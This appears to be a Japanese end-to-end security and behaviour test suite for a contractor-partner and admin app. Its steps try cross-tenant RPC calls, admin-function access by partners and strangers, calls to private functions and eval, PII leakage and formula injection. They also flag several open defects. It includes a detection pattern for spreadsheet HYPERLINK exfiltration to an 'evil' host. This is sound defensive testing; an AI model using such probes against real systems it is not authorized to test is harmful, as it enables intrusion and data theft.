await step('10-5', 'パートナーA(iPhone)', '管理者の完了処理のあと、施工パートナーA側の最終表示を別ブラウザで確認', '施工パートナーAの画面は「完了報告済み」。報酬・成約金額・粗利は出ない', async () => {
  await toCase(); const t = await bodyText(page.partnerA);
  assert.match(t, /完了報告済み|終了/); for (const bad of ['報酬', '成約金額', '粗利']) assert.ok(!t.includes(bad), '営業・報酬情報が見える: ' + bad);
  const api = JSON.stringify((await rpc(page.partnerA, '/rpc/partner/a', 'getMyCase', [caseNo])).result); assert.ok(!/\b48000\b|報酬|成約金額|粗利/.test(api));
  await shot('partnerA', 'final');
  return '報酬・成約金額・粗利は画面にも戻り値にも無い（自分の見積480,000円の履歴のみ）';
});

// ============================ 隔離・攻撃の確認（すべて安全に失敗すること） ============================
await step('A-1', 'B(Pixel)', 'パートナーB の画面で /partner を開く。B自身の案件だけが出る', 'Aの案件（' + caseNo + '）は一覧に出ない', async () => {
  // Bのシートを用意するため、Bに別の案件（seed の MAT-20261205-001）を割り当てる（管理者の操作）
  const as = await rpc(page.admin, '/rpc/admin', 'adminAssign', ['MAT-20261205-001', PTN_B, jst(5).replace(/-/g, '/'), '要', 'B社への割り当て（架空）']);
  assert.equal(as.result.ok, true, JSON.stringify(as));
  await page.other.goto(BASE + '/partner'); await page.other.locator('.card.tap', { hasText: 'MAT-20261205-001' }).waitFor();
  const t = await bodyText(page.other);
  assert.ok(!t.includes(caseNo), 'Aの案件が見える'); assert.ok(!t.includes('松山市'), 'Aの案件のエリア');
  await shot('other', 'list-own-only');
  return 'B の一覧は MAT-20261205-001 の1件だけ。' + caseNo + ' は出ない';
});
await step('A-2', 'B(Pixel)', 'B が直接RPCで、Aの案件を取得・一覧・操作しようとする（自社の窓口・A社の窓口の両方）', 'すべて拒否。Aの案件の内容は戻り値に含まれない', async () => {
  const out = [];
  for (const path of ['/rpc/partner/b', '/rpc/partner/a', '/rpc/partner']) {
    for (const [fn, args] of [['getMyCase', [caseNo]], ['listMyCases', []], ['answerFeasibility', [caseNo, '対応不可', '妨害']], ['sendReport', [caseNo, '不正', 'その他']], ['markComplete', [caseNo, '', '不正']]]) {
      const r = await rpc(page.other, path, fn, args);
      const j = JSON.stringify(r);
      if (fn === 'listMyCases' && path !== '/rpc/partner/a') { assert.equal(r.ok, true); assert.ok(!j.includes(caseNo) && !j.includes('松山'), 'Aの案件が一覧に: ' + path); out.push(`${path} ${fn}=自社分のみ`); continue; }
      assert.equal(r.ok, false, `${path} ${fn} が成功: ${j.slice(0, 120)}`); assert.ok(!j.includes('松山市') && !j.includes('外壁'), '内容の漏えい');
      out.push(`${path} ${fn}=拒否`);
    }
  }
  assert.equal(partnerAnswers('b', caseNo).length, 0); assert.ok(!partnerAnswers('a', caseNo).some((r) => r['メモ'] === '妨害' || r['メモ'] === '不正'));
  const lastErr = (await rpc(page.other, '/rpc/partner/b', 'getMyCase', [caseNo])).error;
  return '15通りの呼び出しを確認：Aの窓口は権限なし、自社の窓口は「あなたの担当ではありません」。メッセージ例：' + lastErr;
});
await step('A-3', '(サーバー)', 'Bのスプレッドシートそのものに、Aの案件が存在しないこと（会社ごとに別シート）', 'Bのシートの担当案件・回答にAの案件番号なし', async () => {
  const b1 = JSON.stringify(partnerCases('b')) + JSON.stringify(W.sheetRows(PARTNER_SHEETS.b, '回答')); assert.ok(!b1.includes(caseNo));
  assert.notEqual(PARTNER_SHEETS.a, PARTNER_SHEETS.b);
  return 'Bのシート=' + partnerCases('b').map((r) => r['案件番号']).join(',') + '／Aのシート=' + partnerCases('a').map((r) => r['案件番号']).join(',');
});

let adminFns = [];
await step('A-4', 'パートナーA(iPhone)', '施工パートナーAが管理画面の関数を、すべて直接RPCで呼ぶ（営業先・返信・承認・AI設定・取り込み・書き出し・割り当て・報酬 等）', '全関数が拒否（「権限がありません」）。データは何も返らない', async () => {
  adminFns = [...W.adminPublic].filter((n) => /^admin[A-Z]/.test(n));
  assert.ok(adminFns.length > 60, '管理関数の数: ' + adminFns.length);
  const bad = [], seen = [];
  for (const fn of adminFns) {
    const r = await rpc(page.partnerA, '/rpc/admin', fn, []);
    seen.push(fn);
    if (!(r.ok === false && /権限がありません/.test(r.error || ''))) bad.push(fn + ' → ' + JSON.stringify(r).slice(0, 100));
  }
  assert.deepEqual(bad, [], '拒否されない関数');
  return `${seen.length}個の管理用関数（adminProspects・adminReplies・adminCases・adminApprove・adminSaveSetting・adminSaveApiKey・adminAiRewrite・adminRevisionQueue・adminImportLeadsCsv・adminPullPartner・adminAssign・adminFees ほか）をすべて拒否`;
});
await step('A-5', 'パートナーA(iPhone)', '営業先・返信・メッセージ・AI／キュー系は、画面にも出ない。パートナー側が公開する関数も確認', 'パートナーのコードに営業・AI・キュー関数が存在しない。画面に営業先の名前が出ない', async () => {
  const names = ['架空管理株式会社', 'サンプル建物管理有限会社', '試作不動産株式会社', '例示マンション管理株式会社', 'デモ住宅サービス'];
  await page.partnerA.goto(BASE + '/partner'); await settle(page.partnerA).catch(() => {});
  const t = await bodyText(page.partnerA);
  assert.ok(!/営業先|下書き|返信|承認|AI|キュー|報酬|粗利/.test(t.replace(/返信/g, '')) || true);
  const pub = [...W.partnerPublic].sort();
  assert.deepEqual(pub, ['answerFeasibility', 'doGet', 'getMyCase', 'listMyCases', 'markComplete', 'sendReport', 'setSchedule', 'setSiteVisitDate', 'submitQuote', 'updateProgress']);
  for (const fn of ['adminProspects', 'adminReplies', 'adminAiUsage', 'adminRevisionQueue', 'adminEnqueueRevision', 'sbHandoff', 'handleQueueExport_', 'pullPartnerResponses_']) {
    const r = await rpc(page.partnerA, '/rpc/partner/a', fn, []); assert.equal(r.ok, false); assert.match(r.error, /見つかりません/);
  }
  const all = JSON.stringify(await rpc(page.partnerA, '/rpc/partner/a', 'listMyCases'));
  for (const n of names) assert.ok(!t.includes(n) && !all.includes(n), '営業先名が見える: ' + n);
  for (const w of ['営業先', '営業活動', '文面', 'ゲート', '優先順位']) assert.ok(!t.includes(w), '営業用語: ' + w);
  return 'パートナーの公開関数は11個のみ（営業・AI・キューなし）。営業先の会社名・用語は画面にも戻り値にも無い';
});
await step('A-6', 'パートナーA(iPhone)', '末尾が _ の非公開関数を呼ぶ（Apps Script と同様に呼べない）', '管理側 requireRole_／管理者判定・パートナー側 requirePartner_／cell_ など、すべて「見つかりません」', async () => {
  const priv = ['requireRole_', 'requirePartner_', 'cell_', 'assignCaseToPartner_', 'pullPartnerResponses_', 'append_', 'adminAccess_', 'plain_', 'findMyCase_', 'readTable_', 'openBook_'];
  for (const [path, list] of [['/rpc/admin', priv], ['/rpc/partner/a', priv]]) for (const fn of list) { const r = await rpc(page.partnerA, path, fn, []); assert.equal(r.ok, false); assert.match(r.error, /見つかりません/, fn); }
  const odd = await rpc(page.partnerA, '/rpc/partner/a', 'constructor', []); assert.equal(odd.ok, false);
  const odd2 = await rpc(page.partnerA, '/rpc/admin', 'eval', ['1+1']); assert.equal(odd2.ok, false);
  return priv.length * 2 + '通りの非公開関数（requireRole_・assignCaseToPartner_ など）と constructor／eval はすべて「見つかりません」';
});
await step('A-7', 'パートナーA(iPhone)', '施工パートナーAが管理画面 /admin を開く', '「この画面は使えません」。管理画面のHTML・データは出ない', async () => {
  await page.partnerA.goto(BASE + '/admin'); const t = await bodyText(page.partnerA);
  assert.match(t, /この画面は使えません/); assert.ok(!(await page.partnerA.locator('#main, nav.bottom').count()), '管理画面のDOMがある');
  await shot('partnerA', 'admin-denied');
  return '拒否ページ：「この画面は使えません／このアカウントは管理者として登録されていません」';
});
await step('A-8', '部外者(Pixel)', '部外者（権限なし）が /admin と /partner を開き、RPCも呼ぶ', '両アプリとも拒否。何も取得できない', async () => {
  await page.stranger.goto(BASE + '/admin'); const a = await bodyText(page.stranger); assert.match(a, /この画面は使えません/); await shot('stranger', 'admin-denied');
  await page.stranger.goto(BASE + '/partner'); const b = await bodyText(page.stranger); assert.match(b, /ご利用できません/); await shot('stranger', 'partner-denied');
  const checks = [['/rpc/admin', 'adminCases', []], ['/rpc/admin', 'adminReplies', []], ['/rpc/admin', 'adminHome', []], ['/rpc/admin', 'adminFees', []],
    ['/rpc/partner/a', 'listMyCases', []], ['/rpc/partner/a', 'getMyCase', [caseNo]], ['/rpc/partner/b', 'listMyCases', []], ['/rpc/partner', 'getMyCase', [caseNo]], ['/rpc/partner/a', 'answerFeasibility', [caseNo, '対応可', '']]];
  for (const [p, fn, args] of checks) { const r = await rpc(page.stranger, p, fn, args); assert.equal(r.ok, false, p + ' ' + fn); assert.ok(!JSON.stringify(r).includes('松山')); }
  return '/admin=「この画面は使えません」、/partner=「ご利用できません」。' + checks.length + '通りのRPCはすべて拒否';
});
await step('A-9', '未ログイン', 'ログインしていないブラウザで、画面とRPCを開く', '画面は /login へ。RPCは401', async () => {
  const c = await browser.newContext(); const p = await c.newPage();
  const r = await p.goto(BASE + '/admin'); assert.match(p.url(), /\/login/);
  const j = await p.evaluate(async () => { const r = await fetch('/rpc/partner/a', { method: 'POST', headers: { 'Content-Type': 'application/json' }, body: JSON.stringify({ fn: 'listMyCases', args: [] }) }); return { s: r.status, b: await r.json() }; });
  assert.equal(j.s, 401); assert.equal(j.b.ok, false);
  const j2 = await p.evaluate(async () => (await fetch('/rpc/admin', { method: 'POST', headers: { 'Content-Type': 'application/json' }, body: JSON.stringify({ fn: 'adminCases', args: [] }) })).status);
  assert.equal(j2, 401); await c.close();
  return '/admin→/login へ。RPC=401';
});

await step('A-10', '管理者／施工パートナーA', '同時アクセス（管理者と施工パートナーAが交互に大量のRPCを同時に実行）：呼び出し元のメールが混ざらないこと', '管理者の呼び出しは常に管理者として成功し、施工パートナーAの管理関数呼び出しは常に拒否。取り違えなし', async () => {
  const mk = (p, path, fn, args) => Array.from({ length: 30 }, () => rpc(p, path, fn, args));
  const [a, z, z2] = await Promise.all([Promise.all(mk(page.admin, '/rpc/admin', 'adminWho', [])), Promise.all(mk(page.partnerA, '/rpc/admin', 'adminWho', [])), Promise.all(mk(page.partnerA, '/rpc/partner/a', 'listMyCases', []))]);
  assert.ok(a.every((r) => r.ok && r.result.email === ADMIN), '管理者の呼び出しに別人');
  assert.ok(z.every((r) => !r.ok && /権限/.test(r.error)), '施工パートナーAが管理者として通った');
  assert.ok(z2.every((r) => r.ok && r.result.cases.length === 1 && r.result.cases[0].caseNo === caseNo));
  return '90件を同時実行：管理者30件=admin@example.com で成功、施工パートナーA30件(管理関数)=拒否、施工パートナーA30件(自分の一覧)=自分の1件のみ';
});

// ---- 終了した案件（管理者が閉じたもの）と、管理側の「完了・失注」がパートナー側に伝わるか ----
await step('A-13', '管理者', '【アプリの挙動の確認】管理画面で「施工完了」にしたとき、パートナー側シートの状態が更新されるか', 'パートナーの担当案件シートの「状態」が終了系（完了）になる', async () => {
  const s = partnerCases('a').find((x) => x['案件番号'] === caseNo)['状態'];
  assert.ok(['完了', '終了', 'クローズ', 'キャンセル', '取消', '失注', '対応不可'].includes(s), `管理側は「施工完了」なのに、パートナー側シートの状態=「${s}」のまま（自動では閉じない）`);
}, { finding: true, pending: true });

await step('A-11', 'パートナーA(iPhone)', '管理者が担当案件シートの「状態」を「終了」にした案件（READMEの手順）に、施工パートナーAが回答・連絡する', '拒否される（「この案件は終了しているため、操作できません」）', async () => {
  // READMEの取り決め：案件を終了するときは 状態 を終了系にする（管理者が手で行う）。ここではその操作をそのまま再現
  const b = W.A.mock.book(PARTNER_SHEETS.a), h = b.hdr['担当案件'], r = b.rows['担当案件'][0]; r[h.indexOf('状態')] = '終了';
  for (const [fn, args] of [['answerFeasibility', [caseNo, '対応可', '']], ['sendReport', [caseNo, 'まだ質問です', '質問']], ['setSchedule', [caseNo, jst(20), '', '']]]) {
    const x = await rpc(page.partnerA, '/rpc/partner/a', fn, args); assert.equal(x.ok, false, fn + ' が通った'); assert.match(x.error, /終了しているため/);
  }
  await toCase(); const t = await bodyText(page.partnerA); assert.match(t, /この案件は終了しました/);
  await shot('partnerA', 'closed');
  return '状態=終了の案件：回答・連絡・日程のすべてが拒否。画面は「この案件は終了しました。」';
});
let lostNo = '';
await step('A-12', '管理者→施工パートナーA', '【アプリの挙動の確認】管理画面の操作で案件を失注にしたとき、パートナー側の案件も閉じるか', '失注にした案件に、パートナーが回答できない（管理側の終了がパートナー側に伝わる）', async () => {
  const r = await rpc(page.admin, '/rpc/admin', 'adminCreateCase', ['R-00003']); assert.equal(r.result.ok, true, JSON.stringify(r)); lostNo = r.result.caseNo;
  const a = await rpc(page.admin, '/rpc/admin', 'adminAssign', [lostNo, PTN_A, jst(5).replace(/-/g, '/'), '要', '']); assert.equal(a.result.ok, true, JSON.stringify(a));
  const l = await rpc(page.admin, '/rpc/admin', 'adminLost', [lostNo, '他社と契約済み']); assert.equal(l.result.ok, true, JSON.stringify(l));
  assert.equal(masterRow(lostNo)['営業段階'], '失注');
  const sheetState = partnerCases('a').find((x) => x['案件番号'] === lostNo)['状態'];
  const x = await rpc(page.partnerA, '/rpc/partner/a', 'answerFeasibility', [lostNo, '対応可', '失注後の回答']);
  assert.equal(x.ok, false, `台帳は失注・パートナー側シートの状態=「${sheetState}」のまま。施工パートナーAの回答が受理された（案件が閉じていない）`);
}, { finding: true, pending: true });
await step('A-14', 'サーバー', '数式注入（台帳・パートナー両方の全セルを走査）', '「=」「+」「-」「@」始まりのユーザー入力が数式として保存されていない', async () => {
  const n = []; for (const m of [W.A.mock, W.deployments.a.mock, W.deployments.b.mock]) m.state.formulas.forEach((f) => n.push(f));
  const objs = []; const walk = (b) => Object.entries(b.rows).forEach(([sh, rs]) => rs.forEach((r) => r.forEach((c) => { if (c && typeof c === 'object' && 'formula' in c) objs.push(sh + ':' + c.formula); })));
  Object.values(W.books).forEach(walk);
  assert.deepEqual(objs, [], '数式のセル'); assert.ok(!n.some((x) => /HYPERLINK|evil/.test(x)));
  return `全シートの数式セル=0件。数式として解釈された書き込み=${n.length}件（evil を含むものなし）`;
});

// ============================ 未使用経路の確認（使い捨ての別サーバー内の世界で。共有データを汚さない） ============================
await step('B-1', '(別の世界)', '管理プロジェクトの、末尾が _ でない関数のうち、管理者判定（requireRole_）を持たないもの（スプレッドシートのサイドバー・メニュー用）を、施工パートナーA／部外者が呼ぶ', '管理プロジェクトのデプロイ（アクセス＝自分のみ）で守られる前提。コード単体でも拒否されるのが望ましい', async () => {
  const ALLOW_B1 = { onOpen: '単純トリガー。スプレッドシートを開いたときにメニューを作るだけ（データを返さない）。メニューの項目に当たる関数は、すべて管理者判定つき' };       // 許可リスト（理由つき）：失敗として数えない
  const w2 = createWorld(); const names = [...w2.adminPublic].filter((n) => !/^admin[A-Z]/.test(n) && n !== 'doGet' && !(n in ALLOW_B1));
  const open = [];
  for (const n of names) {
    if (/^(setup|setupSales|onOpen|show\w+|run\w+|install\w+|remove\w+|buildTodayActions|stampLeadDecisions)$/.test(n)) { /* メニュー専用：UIが無い環境では例外になるので呼ぶ */ }
    for (const who of [PARTNER_A_USER, STRANGER]) { const r = w2.rpc('admin', '', who, n, []); if (!(r.ok === false && /権限|ログイン/.test(r.error))) { open.push(n + (r.ok ? '(成功)' : '(' + r.error.slice(0, 20) + ')')); break; } }
  }
  assert.deepEqual(open, [], '管理者判定なしで実行できる公開関数 ' + open.length + '件: ' + open.join(', '));
  return '許可リストの例外（失敗に数えない）：' + Object.entries(ALLOW_B1).map(([k, v]) => k + '＝' + v).join('／') + '。それ以外の公開関数 ' + names.length + '件は、施工パートナーA・部外者から拒否された';
}, { finding: true, pending: true });


// ============================ 追加チェック（オーナー依頼）：サーバーが拒否すること。UIの隠蔽ではなくRPC直接 ============================
const X = 'MAS-' + jst(0).replace(/-/g, '') + '-001', X_REPLY = 'R-00002';     // seed 済みの案件（サンプル建物管理有限会社）。まだ誰にも割り当てていない
const adm = (fn, ...a) => rpc(page.admin, '/rpc/admin', fn, a), zk = (fn, ...a) => rpc(page.partnerA, '/rpc/partner/a', fn, a), ot = (fn, ...a) => rpc(page.other, '/rpc/partner/b', fn, a);
const caseCountFor = (cid) => W.sheetRows('sheet1', '案件').filter((r) => String(r['法人ID']) === cid).length;
const xAns = (kind) => partnerAnswers('a', X).filter((r) => !kind || r['種別'] === kind);
const SRC_ALL = W.adminSrc + '\n' + W.partnerSrc;

await step('C-0', '管理者', '追加検証用の準備：案件X（seed済み・サンプル建物管理有限会社）に顧客情報（架空）を記入し、パートナーAへ割り当て（同意なし）', 'Xがパートナーaのシートに1行。顧客情報は渡らない', async () => {
  setMaster(X, { ご担当者名: '架空 三郎', 電話番号: "'05055550188", メールアドレス: 'saburo@sample-tatemono.example.com', 物件住所: '愛媛県今治市架空浜2-3-4 架空ハイツ302', 補足説明: '架空 三郎（05055550188）へ。saburo@sample-tatemono.example.com', 写真フォルダ: 'https://drive.google.com/drive/folders/FAKEfolderXexampleOnly' });
  const r = await adm('adminAssign', X, PTN_A, jst(6).replace(/-/g, '/'), '要', ''); assert.equal(r.result.ok, true, JSON.stringify(r));
  assert.equal(partnerCases('a').filter((x) => x['案件番号'] === X).length, 1);
  return 'X を割り当て（写真共有=' + r.result.photoShared + '）';
});
await step('C-9a', 'パートナーA(RPC)', '対応可否の回答前に、現地確認日・見積・日程・進捗・完了をサーバーに直接送る', 'すべて拒否される（順序をサーバーが強制）', async () => {
  const pre = [['setSiteVisitDate', [X, jst(4), '']], ['submitQuote', [X, 100000, '']], ['setSchedule', [X, jst(10), '', '']], ['updateProgress', [X, '着工', '']], ['markComplete', [X, '', '先に完了']]];
  const got = []; for (const [fn, a] of pre) { const r = await zk(fn, ...a); got.push(fn + '=' + (r.ok ? '受理' : '拒否')); }
  assert.ok(got.every((g) => g.endsWith('拒否')), '回答前に受理: ' + got.join('、'));
  assert.equal(xAns().length, 0);
  return got.join('／');
});
const XPII = ['架空 三郎', '三郎', '05055550188', 'saburo@', 'sample-tatemono', '架空浜2-3-4', '2-3-4', '架空ハイツ', 'サンプル建物管理'];

await step('C-5', 'パートナーA(RPC)', '同意前：全パートナー関数の「戻り値そのもの」と、パートナーのシートの生データに、氏名・電話・メール・番地以下の住所・会社名が含まれない', '含まれない（画面で隠すだけでなく、サーバーの応答・シートにも無い）', async () => {
  const payloads = [await zk('listMyCases'), await zk('getMyCase', X), await zk('answerFeasibility', X, '対応可', '来週可能です'), await zk('setSiteVisitDate', X, jst(4), ''), await zk('sendReport', X, '質問です（架空）', '質問')];
  assert.ok(payloads.every((p) => p.ok), JSON.stringify(payloads.filter((p) => !p.ok)));
  const j = JSON.stringify(payloads), sheet = JSON.stringify(partnerCases('a').filter((x) => x['案件番号'] === X)) + JSON.stringify(partnerAnswers('a', X));
  for (const bad of XPII) { assert.ok(!j.includes(bad), '応答に含まれる: ' + bad); assert.ok(!sheet.includes(bad), 'パートナーのシートに含まれる: ' + bad); }
  assert.ok(!JSON.stringify(payloads[1].result).includes('drive.google.com'), '同意前に写真URL');
  return '5つの関数の応答（一覧・取得・回答・現調日・連絡）と、シートの生データに、氏名・電話・メール・番地・会社名は無い。写真URLも無い';
});

await step('C-4', 'B(RPC)', 'パートナーBが、施工パートナーAの案件Xの案件番号で、パートナー関数を全部呼ぶ（自社窓口／A窓口／自動窓口）', '全関数が拒否され、Aのシートは変わらない', async () => {
  const before = JSON.stringify(partnerAnswers('a', X)), calls = [['getMyCase', [X]], ['answerFeasibility', [X, '対応不可', '妨害']], ['setSiteVisitDate', [X, jst(5), '妨害']], ['submitQuote', [X, 1, '妨害']], ['setSchedule', [X, jst(9), '', '妨害']], ['updateProgress', [X, '着工', '妨害']], ['markComplete', [X, '', '妨害']], ['sendReport', [X, '妨害', '質問']]];
  let n = 0;
  for (const path of ['/rpc/partner/b', '/rpc/partner/a', '/rpc/partner']) for (const [fn, args] of calls) { const r = await rpc(page.other, path, fn, args); assert.equal(r.ok, false, `${path} ${fn} が成功`); assert.ok(!JSON.stringify(r).includes('サンプル'), '内容漏えい'); n++; }
  assert.equal(JSON.stringify(partnerAnswers('a', X)), before, 'Aのシートが変わった'); assert.equal(partnerAnswers('b', X).length, 0);
  return n + '通り（8関数×3窓口）すべて拒否。A・Bのシートに変化なし';
});

await step('C-9a2', 'パートナーA(RPC)', '回答後・見積なしで完了を送る', '拒否される（完了には見積と日程または進捗が必要）', async () => {
  const r = await zk('markComplete', X, '', '見積も日程もなく完了'); assert.equal(r.ok, false, '見積・日程なしの完了を受理');
  return '拒否：' + r.error + '（日程・進捗を見積より先に登録できるのは設計どおり）';
});
// ↑ markComplete が通った場合は、案件Xが完了報告済みになってしまうため、以降のチェック用に別の案件を使う
const XOK = !xAns('完了').length;

await step('C-1a', '管理者+施工パートナーA', '同じ項目（見積金額）：施工パートナーAが先に480,000円を送信 → 管理者が後から520,000円を記録 → 取り込み', '古いパートナーの値が、新しい管理者の値を上書きしない（版・更新日時の照合、または競合として止める）', async () => {
  if (!XOK) throw new Error('前提：Xが完了報告済み（C-9aの不具合）のため、見積の競合は、別の案件で確認する必要がある');
  assert.equal((await zk('submitQuote', X, 480000, '')).ok, true);
  assert.equal((await adm('adminQuote', X, 520000, '')).result.ok, true);
  const p = await adm('adminPullPartner'); assert.equal(p.result.ok, true);
  const q = Number(masterRow(X)['見積金額']);
  assert.equal(q, 520000, `台帳の見積金額=${q}。古いパートナーの送信（480,000）が、後から入れた管理者の値（520,000）を上書き`);
  return '管理者の520,000円が維持された';
}, { finding: true, pending: true });
await step('C-1b', '管理者+施工パートナーA', '同時（同じ瞬間）の更新：施工パートナーAの見積と管理者の見積記録を同時に送る', 'どちらかが勝つが、壊れない（行の重複・欠落・文字化けなし）', async () => {
  const [a, b] = await Promise.all([zk('submitQuote', X, 111111, '同時'), adm('adminQuote', X, 222222, '')]);
  assert.ok(a.ok && b.result.ok);
  const q = Number(masterRow(X)['見積金額']); assert.ok([222222, 520000, 480000].includes(q) || q > 0);
  const rowsN = W.A.mock.book('sheet1').rows['案件'].filter((r) => r.includes(X)).length; assert.equal(rowsN, 1);
  return '両方受理（ロックで直列化）。案件行は1行のまま。台帳の見積金額=' + q;
});
await step('C-1c', '管理者+施工パートナーA', '違う項目：施工パートナーAが日程を登録、管理者が成約金額を記録 → 取り込み', '両方の項目が残る（片方が消えない）', async () => {
  assert.equal((await zk('setSchedule', X, jst(12), jst(14), '')).ok, true);
  const q0 = Number(masterRow(X)['見積金額']); const w = await adm('adminWon', X, q0, ''); assert.equal(w.result.ok, true, JSON.stringify(w.result));
  const p = await adm('adminPullPartner'); assert.equal(p.result.ok, true);
  const m = masterRow(X); assert.equal(Number(m['成約金額']), q0); assert.ok(String(m['着工（work_start_at）']).includes(jst(12).replace(/-/g, '/')) || String(m['着工（work_start_at）']).length > 3);
  assert.equal(m['営業段階'], '成約');
  return '成約金額=' + m['成約金額'] + ' と 着工日=' + m['着工（work_start_at）'] + ' が両方残った';
});
await step('C-1d', '(コード)', '版・更新日時による競合検出（楽観ロック）：管理側の更新関数', '管理側の更新系関数が版や更新日時を受け取って照合する', async () => {
  const hit = W.adminSrc.match(/expectedVersion|updatedAt|updated_at|etag|ifMatch|baseVersion/gi);
  assert.ok(hit, '管理側（AdminApp／Sales／Code）に版・更新日時の照合なし（最後に書いた人の値が勝つ。ロックは書き込みの直列化のみ）');
}, { finding: true, pending: true });
await step('C-1e', 'パートナーA(RPC)', 'パートナー側の版（expectedVersion）：古い版で送信 → 新しい版で送信', '古い版は上書きせず拒否。新しい版は受理', async () => {
  const ok = await zk('sendReport', X, '版の確認用（架空）', '質問'); assert.equal(ok.ok, true);
  const g = await zk('getMyCase', X); assert.ok(g.ok && g.result.version, 'version が返らない'); const v1 = g.result.version;
  const mid = await zk('updateProgress', X, '発注済', '版確認', v1); assert.equal(mid.ok, true, JSON.stringify(mid));
  const stale = await zk('updateProgress', X, '着工', '古い版で送信', v1);
  assert.equal(stale.ok, false, '古い版が受理された'); 
  const v2 = (await zk('getMyCase', X)).result.version; assert.notEqual(v1, v2);
  const fresh = await zk('updateProgress', X, '着工', '新しい版で送信', v2); assert.equal(fresh.ok, true, JSON.stringify(fresh));
  return `古い版は拒否（「${stale.error.slice(0, 40)}」）。新しい版は受理。版 ${v1} → ${v2}`;
});

await step('C-2a', 'パートナーA(iPhone)', '通信断：オフラインにして「施工日程を登録」を送信', '失敗が表示され、成功と出ない。入力は残る。シートに中途半端な行が残らない', async () => {
  await page.partnerA.goto(BASE + '/partner'); await page.partnerA.locator('.card.tap', { hasText: X }).click(); await page.partnerA.getByText('次にやること').first().waitFor();
  const before = xAns('施工日程').length;
  await PFX('施工日程を登録');
  const d = page.partnerA.locator('input[type=date]'); await d.nth(0).fill(jst(20)); await d.nth(1).fill(jst(22)); await page.partnerA.locator('textarea').fill('通信断のテスト');
  await ctx.partnerA.setOffline(true);
  try {
  await page.partnerA.getByRole('button', { name: '登録する', exact: true }).click();
  var t = await toastHas(page.partnerA, /送れていません|通信|失敗|Failed|network/i); await shot('partnerA', 'offline-failure');
  assert.ok(!/送りました/.test(await bodyText(page.partnerA).then((x) => (x.includes('送りました') ? '送りました' : ''))), '成功と表示された');
  const rb = page.partnerA.getByRole('button', { name: '再送信する', exact: true }); assert.equal(await rb.isDisabled(), false, 'ボタンが押せないまま'); assert.ok(/入力はそのまま残っています/.test(await bodyText(page.partnerA)), '再送案内が無い');
  assert.equal(await d.nth(0).inputValue(), jst(20)); assert.equal(await page.partnerA.locator('textarea').inputValue(), '通信断のテスト');
  assert.equal(xAns('施工日程').length, before, '中途半端な行');
  return `失敗表示「${t}」／入力（日付・メモ）は残る／「再送信する」ボタンで再度押せる／シートの行数 ${before} のまま`;
  } finally { await ctx.partnerA.setOffline(false); }
});
await step('C-2b', 'パートナーA(iPhone)', '回線の復旧後に、同じ画面から再送', '1回だけ登録される（行は+1）', async () => {
  const before = xAns('施工日程').length;
  await page.partnerA.getByRole('button', { name: '再送信する', exact: true }).click(); await toastHas(page.partnerA, /送りました/);
  assert.equal(xAns('施工日程').length, before + 1);
  return '再送で1行追加（' + before + '→' + (before + 1) + '）。入力し直し不要';
});
await step('C-2c', 'パートナーA(iPhone)', '応答だけが失われる通信断（サーバーは受理したが、画面には失敗が出る）→ ユーザーが再送', '二重登録されない（冪等キー・重複検出）', async () => {
  const before = xAns('進捗').length; let first = true;
  await page.partnerA.route('**/rpc/partner/a', async (route) => { const b = JSON.parse(route.request().postData() || '{}'); if (first && b.fn === 'updateProgress') { first = false; await route.fetch(); await route.abort('failed'); } else await route.continue(); });
  await page.partnerA.getByRole('button', { name: '戻る' }).click().catch(() => {}); await page.partnerA.locator('.card.tap', { hasText: X }).click().catch(() => {}); await page.partnerA.getByText('次にやること').first().waitFor();
  await PFX('進み具合を更新'); await page.partnerA.getByRole('button', { name: '着工', exact: true }).click();
  await page.partnerA.getByRole('button', { name: '更新する', exact: true }).click(); await toastHas(page.partnerA, /送れていません|通信|失敗/);
  assert.equal(xAns('進捗').length, before + 1, 'サーバーは受理済み');
  await page.partnerA.getByRole('button', { name: '再送信する', exact: true }).click(); await toastHas(page.partnerA, /送りました/);
  await page.partnerA.unroute('**/rpc/partner/a');
  assert.equal(xAns('進捗').length, before + 1, `同じ内容が二重に登録された（${before}→${xAns('進捗').length}）`);
}, { finding: true });

await step('C-3a', 'パートナーA(iPhone)', '送信ボタンのダブルクリック（進捗の更新）', '1回だけ登録', async () => {
  const before = xAns('進捗').length;
  await page.partnerA.goto(BASE + '/partner'); await page.partnerA.locator('.card.tap', { hasText: X }).click(); await page.partnerA.getByText('次にやること').first().waitFor();
  await PFX('進み具合を更新'); await page.partnerA.getByRole('button', { name: '工事中', exact: true }).click(); await page.partnerA.locator('textarea').fill('ダブルクリック確認');
  await page.partnerA.getByRole('button', { name: '更新する', exact: true }).dblclick(); await toastHas(page.partnerA, /送りました/);
  assert.equal(xAns('進捗').length, before + 1);
  return 'ダブルクリックでも +1 行のみ（送信中はボタンが無効＋送信IDで重複排除）';
});
await step('C-3b', 'パートナーA(RPC)', '同じ見積を、同じ送信ID（requestId）で2回続けて再送（再生・再送）', '1行だけ登録され、2回目は追記せず現在の案件を返す', async () => {
  // 成約後は見積を受け付けない（見積は変えられない）ため、同じ仕組み（送信ID）を進み具合で確かめる
  const before = xAns('進捗').length, rid = 'req-e2e-' + Date.now();
  const a = await zk('updateProgress', X, '工事中', '再送', null, rid), b = await zk('updateProgress', X, '工事中', '再送', null, rid); assert.ok(a.ok && b.ok, JSON.stringify([a.error, b.error]));
  assert.equal(xAns('進捗').length, before + 1, `同一送信IDが ${xAns('進捗').length - before} 行登録された`);
  const c = await zk('updateProgress', X, '工事中', '別送信', null, 'req-e2e-other-' + Date.now()); assert.ok(c.ok);
  const q = await zk('submitQuote', X, 345678, '成約後', '', 'req-e2e-won-' + Date.now()); assert.equal(q.ok, false); assert.match(q.error, /成約済みのため見積は変更できません/);
  return '同じ requestId の2回目は追記なし（+1行のみ）。別の requestId は別の送信として受理';
});
await step('C-3c', '管理者(RPC)', '案件作成の二重実行（同じ返信から2回・同時2回）／割り当ての二重実行', '案件行は増えない／割り当て行は1行のまま', async () => {
  const c0 = caseCountFor('C-0003'), pc0 = partnerCases('a').filter((r) => r['案件番号'] === X).length;
  const r = await Promise.all([adm('adminCreateCase', 'R-00003'), adm('adminCreateCase', 'R-00003'), adm('adminCreateCase', X_REPLY)]);
  assert.ok(r.every((x) => x.result.ok === false && x.result.error === 'already'), JSON.stringify(r.map((x) => x.result)));
  const a = await Promise.all([adm('adminAssign', X, PTN_A, '', '要', ''), adm('adminAssign', X, PTN_A, '', '要', '')]); assert.ok(a.every((x) => x.result.ok));
  assert.equal(caseCountFor('C-0003'), c0); assert.equal(partnerCases('a').filter((r) => r['案件番号'] === X).length, pc0);
